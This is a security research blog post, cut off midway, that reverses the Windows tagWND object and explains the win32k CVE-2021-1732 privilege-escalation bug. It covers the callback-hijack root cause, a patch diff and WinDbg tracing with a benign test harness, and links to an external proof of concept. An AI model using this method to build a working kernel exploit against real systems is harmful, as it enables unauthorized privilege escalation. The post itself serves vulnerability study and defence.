# Reversing and analyzing TagWND to EoP - CVE-2021-1732

Before we start :

- In this blog, I will be reversing the TagWND object, starting with the older version (in windows 10 1909), then I will reverse it again in current builds of windows 11 and analyze the differences. Later, we will also walkthrough abusing it to EoP on windows 10 covering CVE-2021-1732 mainly.
- The attack chain is named "high quality" and sophisticated by Microsoft (nothing compared to previous blogs), and requires a wake mind to ingest and understand what's going on. This will not be easy from the first time, and you will probably need to read this couple of times to get the hang of it.
- Please inform me if any mistakes are found, I will do my best to make sure they are fixed ASAP.
- The final poc can be found [here](https://github.com/00xAuto/tagWND-CVE-2019-1732/blob/main/poc.cpp).

Some resources that I relied on :

- [CoreSecurity](https://www.coresecurity.com/core-labs/articles/analysis-cve-2022-21882-win32k-window-object-type-confusion-exploit)
- [Qualys](https://threatprotect.qualys.com/2021/02/11/microsoft-windows-privilege-escalation-vulnerability-cve-2021-1732/)
- [DeepWatch](https://www.deepwatch.com/labs/exploit-code-released-for-windows-10-vulnerability/)
- [DBappSecurity's Writeup (web archieve link)](https://web.archive.org/web/20210219014024/https://ti.dbappsecurity.com.cn/blog/index.php/2021/02/10/windows-kernel-zero-day-exploit-is-used-by-bitter-apt-in-targeted-attack/)
- [Iamelli0t's writeup](https://iamelli0t.github.io/2021/03/25/CVE-2021-1732/)
- [evoilbit's HMValidateHandle](https://theevilbit.github.io/posts/a_simple_protection_against_hmvalidatehandle_technique/)
- [palo alto's part 1](https://unit42.paloaltonetworks.com/win32k-analysis-part-1/)
- [part 2](https://unit42.paloaltonetworks.com/win32k-analysis-part-2/)
## 0x00. Background

What is TagWND ? and why are going to talk about it ?

Before we answer these questions, we first need to know where TagWND comes from, and what's the origin of CVE-2021-1732 at the end of this chapter.

In every windows build, we have native kernel drivers and DLLs, one of the main ones are win32k.sys, win32kfull.sys, win32ku.sys, and the list goes on. The idea of finding vulns in these drivers is not as simple as any third party driver, you will mostly likely need to go down the rabbit whole of reversing the driver just to see that half of the functions (or APIs functions) are not documented. It is also not as simple as getting an IOCTL code and tracing the input until it gets called or gets fed into the kernel one way or another, Rather it's more about understanding how UserMode API functions call the functions in these drivers. Because if we look at the current win32k.sys in IDA on any windows machine and look for NtUserCreateProcess for instance, you will not find official Microsoft documentation about it, which is because as microsoft states, "*They are not meant for public use.*"

To start talking about TagWND, we will first need to also understand the origins of it. It usually refers to the "WND" object, which is a windows object with no official documentation after windows 7, which is commonly used by win32k.sys and user32.dll (more on these and reverse engineering them later). It's a data structure that is used to represent and track a "window" object. An example of any window object is you File Explorer window or your cmd window. The reason why it's also commonly targeted by APTs is because it sits at the boundary between unprivileged usermode code and the windows kernel.  

If we look at CVE-2021-1732, which is our case study, we will see that it was discovered and reported by "DBAPPSecurity", which has an amazing blog about it [here](https://web.archive.org/web/20210219014024/https://ti.dbappsecurity.com.cn/blog/index.php/2021/02/10/windows-kernel-zero-day-exploit-is-used-by-bitter-apt-in-targeted-attack/) (I will be using some if it images here to explain the concept), after identifying the exploit in a BITTER APT component (they did this by finding code similarities, IP traces, etc).

That's it for now, let's get into explaining how this works so we can see how to trigger it and get into the fun stuff.

## 0x01. TagWND internally

To move on with the TagWND object, we need to first look at how it allocates memory, then look at a windows API that triggers the call to TagWND.

Applications that pops a "Window" using the CreateWindowEx API, memory should be allocated somewhere. For our case, the TagWND object always allocates itself in something called the "Desktop heap".  

And it is a shared memory region managed by the **Win32k** kernel mode subsystem, that stores user-interface objects such as windows, menus, hooks, and icons for a given desktop.


### 0x01.1 Analyzing the functions to be used

The API is [CreateWindowExA](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-createwindowexw), and simply it's job is to create a window with height, width, color, name, etc. :

<img width="1373" height="1313" alt="image" src="https://github.com/user-attachments/assets/ea6f9796-6245-43da-b2dd-50c09c2e8151" />

Feel free to read the descriptions of these parameter before you continue.

But for our case, if we were to actually write the function, this is how we will write it :

```cpp
HMENU hmenuNormal = CreateMenu();
const WCHAR className[] = L"normalClass";
const WCHAR windowsName[] = L"normalWindow";
HWND hwndNormal = CreateWindowEx(
    WS_EX_NOACTIVATE, 
    className, 
    normalWindow, 
    WS_DISABLED, 
    0, 0, 0, 0, 
    NULL, hmenuNormal, 
    GetModuleHandle(NULL), NULL
);
```
*Where [CreateMenu](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-createmenu) in this case is empty (it doesn't have any arguments). We are just trying to supply the required parameters for now. But it can be filled with menu items by using some other functions.*

- The first parameter, being `dwExStyle`, is the extended window style of the window being created. We can see the valid Extended Window Styles we can use [here](https://learn.microsoft.com/en-us/windows/win32/winmsg/extended-window-styles), or by scrolling to the first parameter and find the "Extended Window Styles" hyperlink.     After looking at it, we see the following options (In which we choose WS_EX_NOACTIVATE, which is basically just prevents a top-level window from being a foregound or "active" window. Feel free to change it) :

<img width="1160" height="1226" alt="image" src="https://github.com/user-attachments/assets/269ecefb-b070-42ce-835b-03c9b4ec8783" />

If we look at the second parameter, being the `lpClassName`, we see the following description from microsoft :

""
If a **null**-terminated string, it specifies the window class name. The class name can be any name registered with the [RegisterClass](https://learn.microsoft.com/en-us/windows/desktop/api/winuser/nf-winuser-registerclassw) or [RegisterClassEx](https://learn.microsoft.com/en-us/windows/desktop/api/winuser/nf-winuser-registerclassexw) function, provided that the module that registers the class is also the module that creates the window. The class name can also be any of the predefined [system class](https://learn.microsoft.com/en-us/windows/desktop/winmsg/about-window-classes) names.
""

Let's look at RegisterClass :

```cpp
ATOM RegisterClassW(
  [in] const WNDCLASSW *lpWndClass
);
```


As mentioned above, it registers a window class for subsequent use in calls for the CreateWindowExA. It takes 1 parameter, and this parameter is the [WNDCLASSA]([WNDCLASSA (winuser.h) - Win32 apps | Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/winuser/ns-winuser-wndclassa)) struct found below :

```cpp
typedef struct tagWNDCLASSA {
  UINT      style;
  WNDPROC   lpfnWndProc;
  int       cbClsExtra;
  int       cbWndExtra;
  HINSTANCE hInstance;
  HICON     hIcon;
  HCURSOR   hCursor;
  HBRUSH    hbrBackground;
  LPCSTR    lpszMenuName;
  LPCSTR    lpszClassName;
} WNDCLASSA, *PWNDCLASSA, *NPWNDCLASSA, *LPWNDCLASSA;
```

This is the currect state of the struct documented by windows, but if we look above it, we the following :

<img width="1451" height="1197" alt="image" src="https://github.com/user-attachments/assets/ab01027c-df73-47e4-829a-a018564cc267" />

If we look at [WNDCLASSEXA](https://learn.microsoft.com/en-us/windows/win32/api/winuser/ns-winuser-wndclassexa), we will see the following struct :

```cpp
typedef struct WNDCLASSEXA {
  UINT      cbSize;
  UINT      style;
  WNDPROC   lpfnWndProc;
  int       cbClsExtra;
  int       cbWndExtra;
  HINSTANCE hInstance;
  HICON     hIcon;
  HCURSOR   hCursor;
  HBRUSH    hbrBackground;
  LPCSTR    lpszMenuName;
  LPCSTR    lpszClassName;
  HICON     hIconSm;
} WNDCLASSEXA, *PWNDCLASSEXA, *NPWNDCLASSEXA, *LPWNDCLASSEXA;
```

Struct `WNDCLASSA` should use `RegisterClassA`. And `WNDCLASSEXA` should use RegisterClassExA.

And it is an extended version of WNDCLASSA, since it adds 2 more fields, the first being cbSize, and the other being hIconSm. Where both can be used with `RegisterClassA` or `RegisterClassExA`.

So to summarize what happens with this parameter, is that we can create a variable name, called className for our example, then after using it in our CreateWindowEx, we should use it with RegisterClassEx (not RegisterClass, since WNDCLASSEXA only works with RegisterClassExA, they are matched pairs and not interchangeable with the older WNDCLASSA/RegisterClassA combo).

How this will work is by creating a new struct (WNDCLASSEXA struct), which will contain the same class name passed in the CreateWindowExA function, then we will pass that struct into RegisterClassEx (before the CreateWindowEx use). When RegisterClassEx runs, it does not just keep our struct sitting around as is. It registers the class name into an atom table, meaning our string gets mapped internally to a small integer ID called an "atom" (don't worry about the naming), and that atom is what actually gets tied to our struct. (containing our lpfnWndProc, cbWndExtra, cbClsExtra, hInstance, and so on).

After using CreateWindowExA with the same name later on, CreateWindowExA will take our class name string, convert it to its atom, and look it up against the atom table instead of literally searching memory for a matching string. Once it finds the matching atom, it pulls out the stored class record and uses the values inside (like cbWndExtra) to build the new window, including allocating the tagWND object with the right amount of extra space. So the struct I registered earlier is not searched for directly, it is reached through this atom lookup step in between.

- lpWindowName will be the name displayed on the title bar.
- This parameter is basically passing one of the parameters from [here](https://learn.microsoft.com/en-us/windows/win32/winmsg/window-styles), which I have not taken my time to analyze because I wasn't really looking for "desgining" my windows since the only reason I will be using it is to develop the exploit from scratch. I passed `WS_DISABLED`, which means the window will not receive input from the user.
- Again, for X, Y, Width and Height, I will be setting all of these to zero just to make life easier.
- For hWndParent, We can make this null.
- For hMenu, we will need to pass the function called "CreateMenu()"
- For hInstance, We will need to create to create an instance of the module associated with the window, and for my case, we don't really have a module to associate it with for now, so I will be passing `GetModuleHandle(NULL)`, which will return the base address of the current executable.
- And Finally, for lpParam, we can pass a NULL.


The struct is also pretty similar, but we will need to pass the same class name in the struct, which we will talk about more later. But here is how it will look like :

```cpp
WNDCLASSEX wndclassexa = { };
. . . 
    wndclassexa.lpszMenuName = NULL;
    wndclassexa.lpszClassName = className;
    wndclassexa.hIconSm = NULL;
```


Finally, for the struct, we need one last thing, being the `lpfnWndProc` parameter.

<img width="735" height="173" alt="image" src="https://github.com/user-attachments/assets/debc05be-a691-46cd-9ee6-4df6a689a2a9" />

Resource can be found [here](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nc-winuser-wndproc) :

<img width="907" height="867" alt="image" src="https://github.com/user-attachments/assets/71fc69d2-a355-487e-aa39-3af72c8ec83c" />

lpfnWndProc expects a pointer to a function, not data. This function is called the window procedure, and it is what Windows will call every time a message is sent to our window, such as when it gets resized, closed, clicked, or anything else happening to it. So instead of filling the struct with data, we are filling it with the address of a function that will later handle all of this on our behalf.

```cpp
LRESULT CALLBACK NormalWinProc(HWND hwnd, UINT wm, WPARAM wp, LPARAM lp)

{
    return DefWindowProc(hwnd, wm, wp, lp);
}
```

---

### 0x01.2 Analyzing internal calls of CreateWindowExA

To further analyze this, let's analyze the CreateWindowExA function via IDA, but before we start analyzing the call to kernel mode and user mode, and from my research on this topic, I think it's best to look at the following images to see how the path looks like :

<img width="1175" height="730" alt="image" src="https://github.com/user-attachments/assets/7549bf87-7d1b-49bd-b75a-fd23852aff26" />
*Image from https://iamelli0t.github.io/2021/03/25/CVE-2021-1732/*

I will divide this into 2 parts that go hand in hand, 1st one will be reversing it and going through each function being called, which eventually will not be enough. The second part is by writing a small program that opens a window and setting a breakpoint inside the program, then setting breakpoints windbg to eventually see the structure of TagWND in the kernel.

So we will basically need to reverse it first, and again later when we open windbg to set our breakpoint to further analysis.

The prefix before CreateWindowExA (or CreateWindowExW), indicates the component that contains that function. So user32!CreateWindowExa means that the first call will be in user32.dll, leading to the next function to inspect, being "CreateWindowInternal" as shown below : 

<img width="1265" height="750" alt="image" src="https://github.com/user-attachments/assets/2608a443-aaef-4d10-b73b-712e3b9c77f3" />

We see that the parameters are passed and then a weird call to "CreateWindowInternal" in the same user32.dll is found, Since "CreateWindowExA" will pass the parameters to CreateWindowInternal, our next step should be looking into it :

<img width="1329" height="728" alt="image" src="https://github.com/user-attachments/assets/e0d3be22-97ec-4c10-8604-b895f1b1e056" />

After further inspection and looking around, we see that we have a call to "VerNtUserCreateWindowEx" :

<img width="1299" height="714" alt="image" src="https://github.com/user-attachments/assets/af8a6621-f81d-4be1-ae38-fb1e62cc4fa3" />

We should see this :

<img width="1547" height="702" alt="image" src="https://github.com/user-attachments/assets/a68bee04-0030-4427-8935-98480061f68e" />

Looking more into that function, we see that we have a very interesting call to "NtUserCreateWindowEx", all of which are all officially undocumented functions :

<img width="1539" height="713" alt="image" src="https://github.com/user-attachments/assets/68b83e8c-2827-42ef-a588-213659a9e8b2" />

If we look closely, we see that the call to NtUserCreateWindowEx is to second user mode system library, being win32u.dll. Note that it will be called ZwUserCreateWindowEx, just because in older versions of windows, user32.dll imported and called ZwUserCreateWindowEx, in other words, to support backwards comppatibility and legacy build-system conventions. 

---

But more importantly, because win32k.sys also has a function called NtUserCreateWindowEx as shown below :

<img width="1517" height="853" alt="image" src="https://github.com/user-attachments/assets/d39ac808-9cc9-4227-9c84-57baab07c70f" />
We will need to remember this when we start debugging later.

---
Back to win32u.dll.

<img width="1734" height="775" alt="image" src="https://github.com/user-attachments/assets/229735b8-4232-458a-aa64-294580e139e2" />


We see that it's quite small and contains a syscall. This is what preforms the ring transmission from ring-3 (User-Mode) to ring-0 (Kernel-Mode). And this is where we **will need to create our simple program** that will call CreateWindowExA, then we debug it in windbg further information beyond the syscall.

From now on, I will be reversing the Windows 10 (1909 build) drivers required for this analysis, then we will compare later with the current versions of the driver.

### 0x01.3 Debugging

We already talked about the CreateWindowExA function above and the struct, we can now construct the minimal program shown below to finally start debugging :

```cpp
#include <stdio.h>
#define UNICODE
#define _UNICODE
#include <Windows.h>

#pragma comment(lib, "user32.lib")
#define offset_cbwndextra 0x58

WNDCLASSEX wndclassexa = { };
const WCHAR className[] = L"normalClass";
const WCHAR windowName[] = L"normalWindow";

LRESULT CALLBACK NormalWinProc(HWND hwnd, UINT wm, WPARAM wp, LPARAM lp)
{
    return DefWindowProc(hwnd, wm, wp, lp);
}
  
int main()
{
    wndclassexa.cbSize = sizeof(WNDCLASSEX);
    wndclassexa.style = CS_VREDRAW | CS_HREDRAW;
    wndclassexa.lpfnWndProc = NormalWinProc;
    wndclassexa.cbClsExtra = 0;
    wndclassexa.cbWndExtra = offset_cbwndextra;
    wndclassexa.hInstance = GetModuleHandle(NULL);
    wndclassexa.hIcon = NULL;
    wndclassexa.hCursor = NULL;
    wndclassexa.hbrBackground = NULL;
    wndclassexa.lpszMenuName = NULL;
    wndclassexa.lpszClassName = className;
    wndclassexa.hIconSm = NULL;

    if (!RegisterClassEx(&wndclassexa))
    {
        printf("[-] Error while registering the normal class: %d\n", GetLastError());
        return 1;
    }
  
    HMENU hMenu = CreateMenu();
    printf("Set breakpoint\n");
    getchar();
    DebugBreak();
    HWND hWnd = CreateWindowEx(
        WS_EX_NOACTIVATE,
        className,
        windowName,
        WS_DISABLED,
        0, 0, 0, 0,
        NULL, hMenu,
        GetModuleHandle(NULL), NULL
        );
        
    printf("[+] Window Class structure address: %p\n", &wndclassexa);
    printf("[+] Menu Handle: %p\n", hMenu);
    printf("[+] Window Handle: %p\n", hWnd);

    printf("[+] Done.\n");
    getchar();
    return 0;
}
```

Compiling with cl.exe :

```powershell
cl.exe test.cpp
```

We first run the program normally :

<img width="437" height="174" alt="image" src="https://github.com/user-attachments/assets/2c503023-d8da-44db-aa16-f09c9680361f" />

then we run the program with windbg attached :

<img width="1757" height="635" alt="image" src="https://github.com/user-attachments/assets/93952669-1c68-4b85-a03c-78a8cdd0fde6" />

<img width="1096" height="730" alt="image" src="https://github.com/user-attachments/assets/388b7cfc-f96a-4934-9eb2-288f3ec30e2c" />

From here, I will now set a breakpoint right before the CreateWindowInternal function minding the offset in the user32.dll of the current windows build : 

<img width="745" height="426" alt="image" src="https://github.com/user-attachments/assets/5f596c6a-8aac-455b-ae35-19ff77b08513" />

I will set a hardware breakpoint on user32 + 7d84, which is the call to the NtUserCreateWindowExA in the "VerNtUserCreateWindowExA" :

<img width="1606" height="635" alt="image" src="https://github.com/user-attachments/assets/666dc61d-9202-4e7b-a4e3-5b605c5e3d64" />


```
.reload /f

ba e1 /p <process address after running !process in the windbg after the debug break> user32+7d84
```


<img width="796" height="246" alt="image" src="https://github.com/user-attachments/assets/27b1191d-7d7f-408f-a574-1a140ac39937" />

We see that we are in user32.dll, if we step in (by pressing "t") , we should now be in win32u.dll :

<img width="466" height="124" alt="image" src="https://github.com/user-attachments/assets/3f6a9fdd-aec6-4ba1-ba94-83374e0be7f0" />

Looking at IDA, we should eventually see the syscall take us to ntdll.

Let's continue stepping in :

<img width="652" height="196" alt="image" src="https://github.com/user-attachments/assets/3b818d69-18d8-48d9-9142-438428445f6c" />

Where KiUserCallbackDispatch is the entry point that Windows uses to when the kernel needs to call a function back in usermode. 

What we can do here though (since if we keep stepping it, we will trigger an exception handler), we can set a breakpoint in the win32k!NtCreateWindowEx, and see how it behaves.

Let's first take a look at how it looks like in IDA :

<img width="1415" height="778" alt="image" src="https://github.com/user-attachments/assets/59a441ae-b331-488c-8fb8-d7686304d4cc" />

And set the breakpoint in windbg to proceed :

And since it's a small function, I will set a breakpoint right before the "guard_disaptch_icall_fptr" Which is CFG :

<img width="776" height="108" alt="image" src="https://github.com/user-attachments/assets/e82828de-4c84-4d08-b501-7e650e795a59" />

and after getting to the "jmp rax" instruction later in the call, we jump to win32kfull!NtUserCreateWindowEx :

<img width="418" height="133" alt="image" src="https://github.com/user-attachments/assets/b2e7a0ef-72e4-4146-a712-ce6fc090175a" />

If we look more into the function in the win32kfull driver, we see that later we have a call to xxxCreateWindowEx :

<img width="1861" height="652" alt="image" src="https://github.com/user-attachments/assets/125889ce-1f16-4cbb-b18f-2cf1ceb475cf" />

We set and hit the breakpoint as shown, then we proceed to step into the function and look into it further in IDA :

<img width="655" height="174" alt="image" src="https://github.com/user-attachments/assets/71ed9489-f43c-4435-9cd5-be15c74b3d35" />

Fast forward in this very large function, we get to what we have been trying to do this whole time. Getting the TagWND object address. 

<img width="1569" height="768" alt="image" src="https://github.com/user-attachments/assets/08879ab1-fc1c-4841-af68-c63d1cd98e78" />

In the image above, we can see that we have something called "HMAllocObject" which does a call to the win32kbase.sys driver. This function/method is mainly responsible for allocating and registering user objects, like in our case, the tagWND structure. If we look at the end of this function in win32kbase, we see that something is being moving into rax before it returns :

<img width="1459" height="723" alt="image" src="https://github.com/user-attachments/assets/3e27b884-3d38-4718-99bc-e714293555b5" />

Back to win32kfull.

<img width="789" height="163" alt="image" src="https://github.com/user-attachments/assets/d962ce89-8184-4b96-b836-c44145c80472" />

Stepping over the call, we should get a value in rax :

<img width="774" height="428" alt="image" src="https://github.com/user-attachments/assets/c165daf8-7f9a-487f-8c04-6c11fc84a733" />

This may look like nothing. But we did all this to get the address of the TagWND object (which is the address stored in rax).

While there is not official documentation of what these parameters actually are, there is unofficial research!

From Palo alto's writeup and analysis [here](https://unit42.paloaltonetworks.com/win32k-analysis-part-1/), they provided the following :

<img width="870" height="566" alt="image" src="https://github.com/user-attachments/assets/ffdd64a4-46cb-44f3-aaf4-edbefe311fcd" />

But this is the user mode struct.

below is a representation of what are the found parameters of the tagWND object in the kernel (the undocumented):

```
kd> dqs rax L120
ffffff20`008327e0  00000000`006a037e -> HWN (as shown above)
ffffff20`008327e8  00000000`00000000 -> Flag
ffffff20`008327f0  ffffff20`049b18a0 -> unknown1
ffffff20`008327f8  ffffc784`d5eabe60 -> unknown2 
ffffff20`00832800  ffffff20`008327e0 -> tagWND.pSelf
ffffff20`00832808  ffffff20`01203880 -> tagWND.pWND 
ffffff20`00832810  00000000`00003880 -> tagWND.pWND -> Desktop heap offset

```

If we happen to inspect unknown1, we will see that it holds our KTHREAD address : 

<img width="943" height="302" alt="image" src="https://github.com/user-attachments/assets/a6c2ec54-93b1-47f2-a965-2f3cba64f7ce" />

For unknown2, at an offset of 0x80 from that address, we find the Desktop Heap base :

<img width="901" height="535" alt="image" src="https://github.com/user-attachments/assets/798161ca-ee93-4786-a390-279d1ec3dcfe" />
*You can see the desktop heap base at the end of the screenshot*

If we further inspect the second unknown object (unknown2), we will also find the unknown2.spmenu :

```
kd> dqs ffffcc8d`366a0af0+0x80
ffffcc8d`366a0b70  ffff8596`41200000 --> Desktop heap base
ffffcc8d`366a0b78  00000000`01400000
ffffcc8d`366a0b80  00000000`0002029e
ffffcc8d`366a0b88  000000a0`00000000
ffffcc8d`366a0b90  000000b0`00000008
ffffcc8d`366a0b98  ffff8596`44c4a900 --> unknown2.spmenu
ffffcc8d`366a0ba0  ffff8596`4077e2f0
ffffcc8d`366a0ba8  ffff8596`44fd3150
ffffcc8d`366a0bb0  00000000`00000001
ffffcc8d`366a0bb8  00000000`00000000
```

So if we wanted to find the desktop heap base, we will first obviously need to find the address of tagWND.

The way to do this is using an interesting API function called HMValidateHandle, located in user32.dll. The main purpose of this function, for our case, is that it allows us to easily obtain the kernel-mode address of the tagWND structure corresponding to a given window handle. This function is called internally by the user32.dll function IsMenu, as shown below (1909 build):

<img width="1327" height="702" alt="image" src="https://github.com/user-attachments/assets/cc19e953-d410-4503-b5af-cb400784bc70" />

If we inspect the current version of user32.dll on Windows 11 26H2, we will see that it doesn't look quite similar :

<img width="1222" height="646" alt="image" src="https://github.com/user-attachments/assets/1b88bf86-9b58-4eb5-8212-02eaeb8efd9b" />

We see that It first calls "HMValidateHandleWithDescriptor", which does the same thing as a `HMValidateHandle`. HMValidateHandle takes the expected object type directly as a single byte (bType), whereas HMValidateHandleWithDescriptor extracts the object type and validation flags from a packed DWORD descriptor.

Let's now go back to the screenshot in the beginning :

<img width="999" height="768" alt="image" src="https://github.com/user-attachments/assets/e89f7e5c-bcea-4a00-8fc0-fec05ca22f7b" />

We went through everything upto and until the xxxClientAllocWindowClassExtraBytes. The rest is mostly to our targeted CVE which will cover later.

but so far, We have took this whole path until xxxCreateWindowEx and then after HMAllocObject, the kernel mode address of tagWND is dropped into rax, which if step over, we get the tagWND structure which we discuessed eailer.

From here, we can now continue on our program to get the tagWND address. Note that we have 1 physical address related to the object, and 2 virtual address. 1 for User Mode, and the other for the kernel. If we happen to get the kernel mode address of tagWND, we can get the Desktop Heap base (which is at an offset of 0x80), And much more (all that will be covered in the triggering the vulnerability chapter). 


## 0x02. Root cause analysis

TL;DR: The xxxClientAllocWindowClassExtraBytes callback hands control to user mode mid-allocation. A hooked callback can set a  flag on the window's extra-bytes field (offset mode and userspace mode, it is now offset mode), then hand the kernel a fake return value when control resumes. Because the kernel never clears or re-checks that flag before trusting the returned value, it ends up treating attacker-controlled data as a valid heap offset leading to out-of-bounds kernel reads/writes.

This vulnerability stems from the `xxxClientAllocWindowClassExtraBytes` callback inside `win32kfull!xxxCreateWindowEx`. The callback lets a kernel struct field and its associated flag fall out of sync with each other.

When `xxxCreateWindowEx` creates a window with a WndExtra region, it invokes `xxxClientAllocWindowClassExtraBytes`, which calls back into user mode to perform the actual WndExtra allocation. From inside a custom version of that callback, an attacker can call `NtUserConsoleControl` with the current window's handle, this changes the kernel struct field pointing to the WndExtra region into an offset instead, and sets a corresponding flag (`|= 0x800`) to mark it as such. The attacker then calls `NtCallbackReturn` from within the same callback, supplying an arbitrary return value. When the callback finishes and control returns to the kernel, that return value overwrites the field, but the flag that was just set is never cleared. From that point on, the kernel uses the unchecked offset value directly for heap addressing, resulting in out-of-bounds access.

Let's now look at what causes this issue. From this [pdf](https://safe.security/wp-content/uploads/windows-win32k-elevation-of-privilege-vulnerability.pdf), we can see the following image :

<img width="742" height="530" alt="image" src="https://github.com/user-attachments/assets/250d0258-1538-465d-bc8b-3a743854e596" />

The "Normal" diagram is how the a normal window should get allocated.

The attack path is for CVE-2021-1732.

Looking at the "Attack" diagram above on the right side, the sequence breaks down into four main steps.

The attacker overwrites their own process's KernelCallbackTable entry for xxxClientAllocWindowClassExtraBytes, pointing it at attacker-controlled code. 
Window creation triggers the callout. xxxCreateWindowEx reaches the point where it needs extra bytes allocated and calls out to what it believes is the legitimate user32!xxxClientAllocWindowClassExtraBytes.  
Inside the hooked function, the attacker calls NtUserConsoleControl against the window handle, which flips the kernel struct's extra-bytes field from "pointer mode" (userspace more) into "offset mode" and sets the 0x800 flag.
Still inside the same hooked callback, the attacker calls NtCallbackReturn with an arbitrary value. Control returns to ring 0, and that value is written into the field the flag now claims is "offset mode", except the flag was only ever supposed to apply transiently, and nothing clears it or revalidates it before the kernel trusts the value.

## 0x03. Diffing the differences between Windows 11 26H2 and Windows 10 1909 

For CVE-2021-1732, the vulnerability stems from the xxxClientAllocWindowClassExtraBytes callback inside win32kfull!xxxCreateWindowEx. Recall from 0x02 that the root cause is a flag that gets set but is never cleared or revalidated before the kernel trusts the field it's guarding. The diff below is largely Microsoft closing exactly that gap, which is adding validation around the callout rather than changing the callout mechanism itself. If we get the win32k.sys driver from both builds and start diffing, we'll see several differences. Instead of using automated diffing tools, I'll manually walk through both versions for the purposes of this blog.

<img width="1907" height="670" alt="image" src="https://github.com/user-attachments/assets/ac3f322b-3cdc-4c30-b3f9-6ff68a928cac" />
***Please note the box highlighted in white is the xxxClientAllocWindowExtraBytes function.***

Shown below :

<img width="1676" height="464" alt="image" src="https://github.com/user-attachments/assets/717a8b27-efe6-46ee-a140-a68931759887" />

The disassembly on the right is the current "P" (patched) version of win32kfull.sys.
The left one is the win32kfull.sys for the Windows 10 build 1909.

Before we proceed, we need to note something interesting that we are going to debug after comparing both versions, which is in the block right before the the xxxClientAllocWindowExtraBytes call.

<img width="691" height="241" alt="image" src="https://github.com/user-attachments/assets/28df8a65-435e-4dfc-ac06-f3adaf94e5a3" />
<img width="691" height="241" alt="image" src="https://github.com/user-attachments/assets/08020e01-be8b-46d0-8fcf-05585416a56f" />

Where this length is moved into rcx. If do some research on the xxxClientAllocWindowExtraBytes function, we see the following :

```cpp
VOID NTAPI _xxxClientAllocWindowClassExtraBytes(
    PULONG pcbWndExtra // Pointer to a ULONG containing cbWndExtra
);
```

In our case, the length here is the amount of extra bytes to be allocated. We will see that in windbg our cbWndExtra parameter in our struct is 0x58 in windbg in a second.

---

Looking at the block the gets called right before the call to "xxxClientAllocWindowExtraBytes", we see  something interesting :

<img width="1905" height="864" alt="image" src="https://github.com/user-attachments/assets/8a106e6a-1459-4b46-a88d-c08b0164839d" />

If we look closely on the patched version, we see that there is an interesting call for "MicrosoftTelemetryAssertTriggeredArgsKM",  If we look into it, we see another call to "MicrosoftTelemetryAssertTriggeredWorker" :

<img width="652" height="407" alt="image" src="https://github.com/user-attachments/assets/7880ac77-9435-4a49-9262-4ba9d30a9774" />

Looking into that function, we see one more huge function which leads to the last function, being "TakeTelemetryAssertsLock" :

<img width="935" height="804" alt="image" src="https://github.com/user-attachments/assets/e7d1d387-c671-41e2-8207-8bfea6e8dcd1" />

<img width="866" height="583" alt="image" src="https://github.com/user-attachments/assets/5b8eb828-aa79-4526-a797-ef2b5c4a2db0" />


Looking it it, see that It calls "KeGetCurrentIrql", where if we recall correctly, are only 3 possible levels. DISPATCH_LEVEL, APC_LEVEL and PASSIVE_LEVEL.

Searching more into the "MicrosoftTelemetryAssertTriggeredArgsKM" function, we see that it does one really curical thing. Instead of triggering a bug check/BSOD whenever something is violated, etc. It silently records the telementary event with the moduile name, source, file hash, arguments and then continue execution. 

But this is before the xxxClientAllocWindowExtraBytes function is called. 

Let's look into that function and compare.

<img width="1908" height="815" alt="image" src="https://github.com/user-attachments/assets/eca3f964-8ac0-450e-aa67-8f6ad163e791" />

We first see that the 2 big blocks at the beginning are actually 1 block in the patched version. If we look at the block in the middle between the 2 big blocks, we see that there is another condition if dl is not equal to zero :

<img width="782" height="315" alt="image" src="https://github.com/user-attachments/assets/8321effb-2749-4482-8029-2f6e410d5ab3" />

Assuming the "dl" register is not equal to zero, it will trigger a bug check.

Keeping in mind that this is the function that we will hook our calls too, Let's break at the xxxClientAllocWindowExtraBytes functionin windbg knowing the line that's already used :

```cpp
#include <stdio.h>
#define UNICODE
#define _UNICODE
#include <Windows.h>

#pragma comment(lib, "user32.lib")
#define offset_cbwndextra 0x58

. . .

    wndclassexa.cbWndExtra = offset_cbwndextra; // this is 0x58
. . . 

    printf("[+] Done.\n");
    getchar();
    return 0;
}
```

Let's set our breakpoint and inspect all registers.


<img width="750" height="483" alt="image" src="https://github.com/user-attachments/assets/caa63869-ae80-44d6-92cb-cac59b2c0225" />

We see that we control that argument. 

looking at the patch, we see the following :

<img width="1071" height="542" alt="image" src="https://github.com/user-attachments/assets/ea23059f-7728-4e98-ad75-cbec91603b07" />
*From elliot's blog because I wasn't able to get an older win32kfull.sys for better patch represenation*

The function briefly hands control to user mode (via xxxClientAllocWindowClassExtraBytes) to allocate extra memory for a window. The highlighted block is Microsoft's fix: before using the result of that callout, the kernel now double-checks that the window still exists and is in a valid state. Only if those checks pass does it proceed. 

although this is a patched version of the driver, if we execute the full poc, we get a blue screen as shown by DBappSecurity ([here](https://web.archive.org/web/20210219014024/https://ti.dbappsecurity.com.cn/blog/index.php/2021/02/10/windows-kernel-zero-day-exploit-is-used-by-bitter-apt-in-targeted-attack/)) and my attempt below :

<img width="950" height="545" alt="image" src="https://github.com/user-attachments/assets/b74dd945-2b8b-4e54-8cf9-564eac2f0d55" />


To summarize this mess, the old version trusted the callback's return value unconditionally. The patched version brackets the callout with checks on both sides, logging suspicious state beforehand, and refusing to use the result afterward unless the window's identity and flag state are exactly what they were before the callout ran.

## 0x04. Triggering the vulnerability to EoP

### HMValidateHandle

to build on the script we had earlier shown below :

```cpp
#include <stdio.h>
#define UNICODE
#define _UNICODE
#include <Windows.h>

#pragma comment(lib, "user32.lib")
#define offset_cbwndextra 0x58

WNDCLASSEX wndclassexa = { };
const WCHAR className[] = L"normalClass";
const WCHAR windowName[] = L"normalWindow";

LRESULT CALLBACK NormalWinProc(HWND hwnd, UINT wm, WPARAM wp, LPARAM lp)
{
    return DefWindowProc(hwnd, wm, wp, lp);
}
  
int main()
{
    wndclassexa.cbSize = sizeof(WNDCLASSEX);
    wndclassexa.style = CS_VREDRAW | CS_HREDRAW;
    wndclassexa.lpfnWndProc = NormalWinProc;
    wndclassexa.cbClsExtra = 0;
    wndclassexa.cbWndExtra = offset_cbwndextra;
    wndclassexa.hInstance = GetModuleHandle(NULL);
    wndclassexa.hIcon = NULL;
    wndclassexa.hCursor = NULL;
    wndclassexa.hbrBackground = NULL;
    wndclassexa.lpszMenuName = NULL;
    wndclassexa.lpszClassName = className;
